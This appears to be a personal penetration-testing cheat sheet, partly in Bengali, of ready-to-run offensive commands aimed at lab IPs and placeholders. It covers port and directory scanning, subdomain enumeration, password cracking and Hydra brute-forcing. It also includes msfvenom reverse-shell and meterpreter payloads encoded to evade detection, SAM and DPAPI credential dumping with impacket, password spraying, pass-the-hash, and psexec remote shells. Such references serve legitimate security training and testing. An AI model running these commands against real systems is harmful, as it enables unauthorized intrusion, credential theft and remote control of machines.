# tty_shell 

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```
```bash
script -qc bash /dev/null
```
```bash
export TERM=xterm
```
# Port Scan 
## 1. Nmap
```bash
nmap -sS -sV -sC -vv -T5 10.16.64.80 -oN Scane.txt -A
```
## 2. Rustscan
```bash
rustscan -a 10.16.64.80 --ulimit 5000 -- -A -sS -sV -sC -oN Scane_result.txt
```


# Directory Brute-forcing 

## 1. Gobuster 
```bash
gobuster dir -u http://10.16.64.80 -w /usr/share/wordlists/dirb/common.txt
```
```bash
gobuster dir -u https://10.49.135.149:8443 -w /usr/share/wordlists/dirb/common.txt -k
```
```bash
gobuster dir -u http://example.com -w /usr/share/wordlists/dirb/common.txt -x php,txt,html
```
```bash
gobuster dir -u http://10.49.145.133 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -e php,txt,html
```
```bash
gobuster dir -u https://10.49.135.149:8443 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x .txt,js,html,conf,zip,bak,py -k
```


## 2. Dirsearch 
```bash
dirsearch -u http://example.com -e php,html,js
```
## 3. Fuff (Fuzz Faster U Fool) 
```bash
ffuf -w /usr/share/wordlists/dirb/common.txt -u http://example.com
```

## 4. Feroxbuster 
```bash
feroxbuster -u http://example.com -w /usr/share/wordlists/dirb/common.txt
```
```bash
feroxbuster -u https://10.49.135.149:8443/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt -k
```

## 5. Dirb 
```bash
dirb http://example.com /usr/share/wordlists/dirb/common.txt
```
```bash
dirb http//10.49.135.149
```
```bash
dirb https://10.49.135.149:8443
```

## 6. Linux 
```bash
find / -type d -name "folder_name" 2>/dev/null
```
```bash
find . -type f -iname "Login Data" 2>/dev/null
```
```bash
ls -d */
```
```bash
locate "folder_name"
```

## 7. Windows CMD 

```bash
dir /AD /S /B
```
```bash
dir /S /P "folder_name"
```


# Subdomain Enumeration 

## 1. All Subdomain
```bash
subfinder -d example.com -o subdomains.txt
```
```bash
assetfinder --subs-only example.com > subdomains.txt
```
```bash
amass enum -passive -d example.com -o subdomains.txt
```
```bash
findomain -t example.com -u subdomains.txt
```
```bash
curl -s "https://crt.sh" | jq -r '.[].name_value' | sort -u
```
```bash
gobuster dns -d example.com -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```
```bash
gobuster vhost -u http://incognito.com -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain
```
## 2. Alive Subdomain Filter
```bash
subfinder -d megacorpone.com | httpx-toolkit
```

## 3. Filtering active or 'alive' subdomains (HTTP Probing)
```bash
httpx -l all_subdomains.txt -silent -o alive_subdomains.txt
```


## 4. For additional information (including Status Code and Title)
```bash
httpx -l all_subdomains.txt -sc -title -tech-detect -o alive_details.txt
```
## 5. The entire task in one line (One-Liner)
`If you wish, you can use a pipe (|) to find subdomains and filter for the active ones—all in a single command:`
```bash
subfinder -d example.com -silent | httpx -silent -o alive.txt
```


# Vulnerability Scanning 

## 1. Nuclei 

```bash
nuclei -u https://example.com
```
```bash
nuclei -l live_subdomains.txt -o nuclei_results.txt
```
```bash
nuclei -u https://example.com -s critical,high
```
```bash
nuclei -update-templates
```

## 2. Nmap 

```bash
nmap -sV --script vuln 192.168.1.1
```
```bash
nmap -p 445 --script smb-vuln* 192.168.1.1
```


## 3. Nikto

```bash
nikto -h http://example.com
```

## 4. WPScan (WordPress) 
User Enumeration
```bash
wpscan --url http://10.49.171.185/blog -e u
```
Password Brute-Force
```bash
wpscan --url http://10.49.171.185/blog -U admin -P /usr/share/wordlists/rockyou.txt
```
```bash
wpscan --url https://example.com --enumerate p,t,u
```
```bash
P=Plugins  T=Themes U=Users
```

## 5. SQLMap (SQL Injection) 

```bash
sqlmap -u "http://example.com" --batch --dbs
```

## 6. Dalfox (XSS - Cross-Site Scripting) 

```bash
dalfox url "http://example.com"
```


## 7. পূর্ণাঙ্গ সিস্টেম ও নেটওয়ার্ক স্ক্যানার (GUI / Enterprise Tools) 

`অটোমেটেড ড্যাশবোর্ড ও বিস্তারিত রিপোর্টের জন্য নিচের টুলগুলো সবচেয়ে বেশি ব্যবহৃত হয়:`


• OpenVAS (Greenbone): ওপেন-সোর্স এবং সম্পূর্ণ ফ্রি নেটওয়ার্ক ভালনারেবিলিটি স্ক্যানার।

• Nessus: ইন্ডাস্ট্রি স্ট্যান্ডার্ড কমার্শিয়াল স্ক্যানার (হোম ল্যাবের জন্য Nessus Essentials ফ্রি)।

• OWASP ZAP: ওয়েব অ্যাপ্লিকেশন স্ক্যানিংয়ের জন্য ফ্রি ও ওপেন-সোর্স টুল।


# Passwords Crack 

## 1. Hashcat 

#### 1.1 মৌলিক সিনট্যাক্স (Basic Syntax) 

```bash
hashcat -m <hash_type> -a <attack_mode> <hash_file> <wordlist_or_mask>
```

#### 1.2 রুলস ব্যবহার (-r): ওয়ার্ডলিস্টের শব্দগুলোকে পরিবর্তন (যেমন: বড় হাতের অক্ষর বা সংখ্যা যোগ) করে ক্র্যাক করা। 

```bash
hashcat -m 0 -a 0 hashes.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```

#### 1.3 ফলাফল সেভ করা (-o): ক্র্যাক হওয়া পাসওয়ার্ড নির্দিষ্ট ফাইলে সংরক্ষণ করা। 

```bash
hashcat -m 0 -a 0 hashes.txt rockyou.txt -o cracked.txt
```

#### 1.4 ক্র্যাক হওয়া পাসওয়ার্ড দেখা (--show): আগে ক্র্যাক হওয়া পাসওয়ার্ডগুলো potfile থেকে দেখা। 

```bash
hashcat -m 0 hashes.txt --show
```
#### 1.5 বাকি থাকা হ্যাশ দেখা (--left): যেগুলো এখনো ক্র্যাক হয়নি তা দেখা। 

```bash
hashcat -m 0 hashes.txt --left
```
#### 1.6 ইউজারনেমসহ ফাইল হ্যান্ডেল করা (--username): ফাইলে username:hash ফরম্যাট থাকলে। 

```bash
hashcat -m 1000 hashes.txt rockyou.txt --username
```
#### 1.7 সেশন সেভ ও রিজিউম (--session / --restore) 

```bash
hashcat -m 0 hashes.txt rockyou.txt --session my_work
hashcat --restore --session my_work
```
#### 1.8 হার্ডওয়্যার তথ্য দেখা (-I): উপলব্ধ CPU এবং GPU ডিভাইসগুলোর তালিকা দেখা। 

```bash
hashcat -I
```
#### 1.9 স্পিড ওয়ার্কলোড (-w): 1 (কম লোড) থেকে 4 (সর্বোচ্চ লোড/স্পিড) পর্যন্ত সেট করা। 

```bash
hashcat -m 0 hashes.txt rockyou.txt -w 3 -O
```


## 2. John The Ripper 

`(passphrase-protected) SSH প্রাইভেট কী (id_rsa)-কে এমন একটি ফরম্যাটে (হ্যাশ) রূপান্তর করতে ব্যবহৃত হয়`

```bash
/usr/share/john/ssh2john.py id_rsa > hash.txt
```
```bash
ssh2john id_rsa > hash.txt
```

#### 2.1 ওয়ার্ডলিস্টের সাথে রুলস ব্যবহার করা (Wordlist + Rules) 

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```
#### 2.2 আরও শক্তিশালী রুলস সেট (Jumbo বা All) 

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt --rules hash.txt
```
```bash
john --wordlist=/usr/share/wordlists/rockyou.txt --rules=Jumbo hash.txt
```
```bash
john --wordlist=/usr/share/wordlists/rockyou.txt --rules=All hash.txt
```
#### 2.3 নির্দিষ্ট হ্যাশ ফরম্যাট উল্লেখ করে দেওয়া (--format) 
`অনেক সময় hash.txt ফাইলে কী ধরনের হ্যাশ আছে তা John একা বুঝতে পারে না। তখন ওয়ার্ডলিস্টের সাথে ফরম্যাট উল্লেখ করে দিতে হয়: 
(এখানে raw-md5-এর জায়গায় nt, bcrypt, raw-sha256, বা zip ইত্যাদি বসানো যায়।)`

```bash
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```


 #### 2.4 হাইব্রিড অ্যাটাক (Wordlist + Mask) 

`ওয়ার্ডলিস্টের প্রতিটি শব্দের শুরুতে বা শেষে নির্দিষ্ট প্যাটার্ন (যেমন: ২টি সংখ্যা বা ১টি স্পেশাল ক্যারেক্টার) যোগ করে ক্র্যাক করতে
(এখানে ?w মানে ওয়ার্ডলিস্টের শব্দ এবং ?d?d মানে শেষে ২টি সংখ্যা, যেমন: admin12)।`


```bash
john --wordlist=/usr/share/wordlists/rockyou.txt --mask='?w?d?d' hash.txt
```
#### 2.5 একাধিক ওয়ার্ডলিস্ট একসাথে ব্যবহার করা (Pipe / Stdout) 

```bash
cat list1.txt list2.txt | john --pipe hash.txt
```

 #### 2.6 ওয়ার্ডলিস্ট থেকে নির্দিষ্ট দৈর্ঘ্যের পাসওয়ার্ড ফিল্টার করে চালানো

`ধরুন আপনি জানেন পাসওয়ার্ডটি কমপক্ষে ৮ অক্ষরের এবং সর্বোচ্চ ১২ অক্ষরের, তাহলে ছোট বা বড় শব্দগুলো বাদ দিয়ে দ্রুত ক্র্যাক করতে:`

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt --min-length=8 --max-length=12 hash.txt
```

# Msfvenom Payloads Making 

## 1. Linux 

```bash
msfvenom -l payloads
```
```bash
msfvenom -l payloads | gerp linux
```
```bash
msfvenom -p linux/x86/shell/reverse_tcp LHOST=192.168.142.128 LPORT=4444 --platform linux -a x86 -f elf -o virus.elf
```

#### 1.1 With Encoders 

```bash
msfvenom -p linux/x86/shell/reverse_tcp LHOST=192.168.142.128 LPORT=4444 --platform linux -a x86 -f elf -e x86/shikata_ga_nai -o viirus_encoders.elf
```
#### 1.2 Iteration Value Add 

```bash
msfvenom -p linux/x86/shell/reverse_tcp LHOST=192.168.142.128 LPORT=4444 --platform linux -a x86 -f elf -e x86/shikata_ga_nai -i 10000 -o viirus_encoders_iteration.elf
```

## 2. Windows 

```bash
msfvenom -l payloads
```
```bash
msfvenom -l payloads | gerp  windows
```
```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.142.128 LPORT=4444 --platform windows -a x64 -f exe  -o windows.exe
```
#### 2.1 With Encoders 
```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.142.128 LPORT=4444 --platform windows -a x64 -f exe -e x86/shikata_ga_nai -o windows.exe
```
#### 2.2 Iteration Value Add 
```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.142.128 LPORT=4444 --platform windows -a x64 -f exe -e x86/shikata_ga_nai -i 10000 -o windows.exe
```

# Brute Force Attack 

## 1. Hydra 

#### 1. Basic Command Syntax

```bash
hydra [OPTIONS] <target_ip_or_domain> <protocol>
```
#### 1.2 SSH (Single User, Password List) 
`SSH (একটি ইউজারনেম ও পাসওয়ার্ড লিস্ট)`

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt -t 4 192.168.142.129 ssh
```
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt -t 4 ssh://192.168.142.129 
```

#### 1.3. FTP (Username List & Password List) 
`FTP (ইউজারনেম লিস্ট ও পাসওয়ার্ড লিস্ট)`

```bash
hydra -L usernames.txt -P passwords.txt 192.168.142.129 ftp
```
```bash
hydra -L usernames.txt -P passwords.txt ftp://192.168.142.129 
```

#### 1.4 HTTP POST Form (Web Login Page) 
`HTTP POST Form (ওয়েব লগইন পেজ)
এর জন্য লগইন পাথ, রিকোয়েস্ট বডি (^USER^ এবং ^PASS^ ব্যবহার করে) এবং ভুল লগইনে যে এরর মেসেজ আসে তা উল্লেখ করতে হয়`

```bash
hydra -l admin -P passwords.txt example.com http-post-form "/login.php:user=^USER^&pass=^PASS^:Invalid credentials"
```
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt 127.0.0.1 -s 8080 http-post-form "/j_acegi_security_check:j_username=^USER^&j_password=^PASS^:Invalid username or password"
```

## 2. Metasploit Framwork 

```bash
nmap -sV -p 21 192.168.142.129
```
```bash
msfconsole
msfconsole -q
```
```bash
search ftp_login
```
```bash
use 0
auxiliary/scanner/ftp/ftp_login
```
```bash
show options
info
```
```bash
set RHOSTS 192.168.142.129
```
```bash
set RPORT 21
```
```bash
set LHOST 192.168.142.128
```
```bash
set LPORT 4444
```
```bash
set USER_FILE /home/kali/Desktop/Metasploit_2/usernames.txt
```
```bash
set PASS_FILE /home/kali/Desktop/Metasploit_2/Passwords.txt
```
```bash
set USER_AS_PASS true
```
```bash
exploit
run
```

# impacket-secretsdump 

```bash
impacket-secretsdump -sam Windows/System32/config/SAM \
-security Windows/System32/config/SECURITY \
-system Windows/System32/config/SYSTEM \
LOCAL
```
Single Line

```bash
impacket-secretsdump -sam Windows/System32/config/SAM -security Windows/System32/config/SECURITY -system Windows/System32/config/SYSTEM LOCAL
```

impacket-dpapi Masterkey

```bash
impacket-dpapi masterkey \
-file "Users/vera/AppData/Roaming/Microsoft/Protect/S-1-5-21-2529683458-431225740-1723070931-1000/c90719ef-5b98-474e-b934-136d606a702a" \
-sid "S-1-5-21-2529683458-431225740-1723070931-1000" \
-password "minivera"
```
Single Line

```bash
impacket-dpapi masterkey -file "Users/vera/AppData/Roaming/Microsoft/Protect/S-1-5-21-2529683458-431225740-1723070931-1000/c90719ef-5b98-474e-b934-136d606a702a" -sid "S-1-5-21-2529683458-431225740-1723070931-1000" -password "minivera"
```

Python3 Masterkey

```bash
python3 /usr/share/doc/python3-impacket/examples/dpapi.py masterkey \
-file <MASTERKEY_FILE> \
-sid <USER_SID> \
-password 'minivera'
```


# Passwords Wordlist Making 

use Terminal
```bash
seq -w 0000 9999 > passwords.txt
```
Use Nano Editor
```bash
#!/bin/bash
for i in $(seq -w 0000 9999); do
    echo "$i" >> passwords.txt
done
```
Showing Result
```bash
head -n 5 passwords.txt && tail -n 5 passwords.txt
```

# Python SMTP Debugging Server (aiosmtpd) 

```bash
python3 -m aiosmtpd -n -l 0.0.0.0:25 -c aiosmtpd.handlers.Debugging stdout
```
or
```bash
aiosmtpd -n -l 0.0.0.0:25 -c aiosmtpd.handlers.Debugging stdout 
```

  # 📋 1. SMB Scanning and Enumeration with Nmap
`To check whether SMB ports (139 and 445) are open on the target machine and to identify any vulnerabilities:`

### 1.1 Run all SMB enumeration scripts
```bash
nmap -p 139,445 --script "smb-enum*" <TARGET_IP>
```

### 1.2 SMB Version and OS Detection
```bash
nmap -p 139,445 --script smb-os-discovery <TARGET_IP>
```
### 1.3 Checking for all SMB vulnerabilities (EternalBlue/MS17-010)
```bash
nmap -p 139,445 --script "smb-vuln*" <TARGET_IP>
```


# 🎯 2. Share List and Access (smbclient)

### 2.1 Viewing the share list without a password (Null Session)
```bash
smbclient -L //<TARGET_IP>/ -N
```
### 2.2 View the share list using a username and password
```bash
smbclient -L //<TARGET_IP>/ -U <USERNAME>
```
### 2.3 Connecting to a specific share (Anonymous)
```bash
smbclient //<TARGET_IP>/<SHARE_NAME> -N
```
### 2.4 Connected (Authenticated) to a specific share
```bash
smbclient //<TARGET_IP>/<SHARE_NAME> -U <USERNAME>
```
### 2.5 Forcing a connection using the legacy SMBv1 protocol
```bash
smbclient -N //<TARGET_IP>/<SHARE_NAME> --option="client min protocol"=LANMAN1
```
### 2.6 Commands within the smbclient shell:
```bash
• ls — list files and folders
• cd <folder> — change directory
• get <filename> — download a file
• put <filename> — upload a file
• mget * (with recurse ON and prompt OFF) — download all files at once
```

# 🔍3. Checking Permissions and Locating Files (smbmap)
`smbmap is highly effective for getting a quick overview of which shares have READ or WRITE permissions.`
### 3.1 Null Session Check
```bash
smbmap -H <TARGET_IP>
```
### 3.2 Check using a guest user
```bash
smbmap -H <TARGET_IP> -u guest
```
### 3.3 Check using a specific username and password
```bash
smbmap -H <TARGET_IP> -u <USERNAME> -p <PASSWORD>
```
### 3.4 List all files within the share recursively
```bash
smbmap -H <TARGET_IP> -u <USERNAME> -p <PASSWORD> -R
```


# 👑 4. Detailed Enumeration (enum4linux / enum4linux-ng)
`To retrieve complete information regarding users, groups, password policies, and shares:`

### 4.1 Enumerating all types of information
```bash
enum4linux -a <TARGET_IP>
```
### 4.2 Using the modern and faster version (enum4linux-ng)
```bash
enum4linux-ng -A <TARGET_IP>
```
# ⚡ 5. NetExec (formerly CrackMapExec) Commands
`NetExec is the most powerful tool for network enumeration, password spraying, and post-exploitation.`

### 5.1 View host and SMB version information
```bash
netexec smb <TARGET_IP>
```
### 5.2 Viewing the share list (Null Session and Authenticated)
```bash
netexec smb <TARGET_IP> -u '' -p '' --shares
netexec smb <TARGET_IP> -u <USER> -p <PASS> --shares
```
### 5.3 Enumerating domain or local users
```bash
netexec smb <TARGET_IP> -u <USER> -p <PASS> --users
```
### 5.4 RID Brute-forcing (discovering usernames)
```bash
netexec smb <TARGET_IP> -u guest -p '' --rid-brute
```
### 5.5 View password policy
```bash
netexec smb <TARGET_IP> -u <USER> -p <PASS> --pass-pol
```
### 5.6 Password Spraying
```bash
netexec smb <TARGET_IP> -u users.txt -p 'Password123!' --continue-on-success
```
### 5.7 Dumping the SAM hash (if Admin access is available)
```bash
netexec smb <TARGET_IP> -u <ADMIN_USER> -p <PASS> --sam
```
### 5.8 Pass-the-Hash (PtH) attack
```bash
netexec smb <TARGET_IP> -u Administrator -H <NTLM_HASH>
```
# 🔐 6. RPC Enumeration (rpcclient)
`Extracting system information using RPC (Remote Procedure Call) over SMB`

### 6.1 Connecting via a Null Session
```bash
rpcclient -U "" -N <TARGET_IP>
```
### 6.2 Internal commands
```bash
• srvinfo — Server information
• enumdomusers — List of domain users
• enumdomgroups — List of domain groups
• queryuser <RID> — Detailed information for a specific user
```
# 🛡️7. Impacket Tools (Remote Code Execution and Enumeration)
`Performing RCE and dumping using the Python-based Impacket toolkit`

### 7.1 Obtaining a remote shell (psexec and smbexec)
```bash
impacket-psexec <DOMAIN>/<USER>:<PASS>@<TARGET_IP>
impacket-smbexec <DOMAIN>/<USER>:<PASS>@<TARGET_IP>
```
### 7.2 Obtaining a shell via Pass-the-Hash
```bash
impacket-psexec -hashes :<NTLM_HASH> Administrator@<TARGET_IP>
```
### 7.3 Dumping users via the SAMR protocol
```bash
impacket-samrdump <DOMAIN>/<USER>:<PASS>@<TARGET_IP>
```
# 🚇8. Brute-force and Local Mounting

### 8.1 Brute-forcing passwords with Hydra
```bash
hydra -L users.txt -P passwords.txt smb://<TARGET_IP>
```
### 8.2 Mounting an SMB share on a Linux system
```bash
sudo mount -t cifs //<TARGET_IP>/<SHARE_NAME> /mnt/smb -o username=<USER>,password=<PASS>
```
































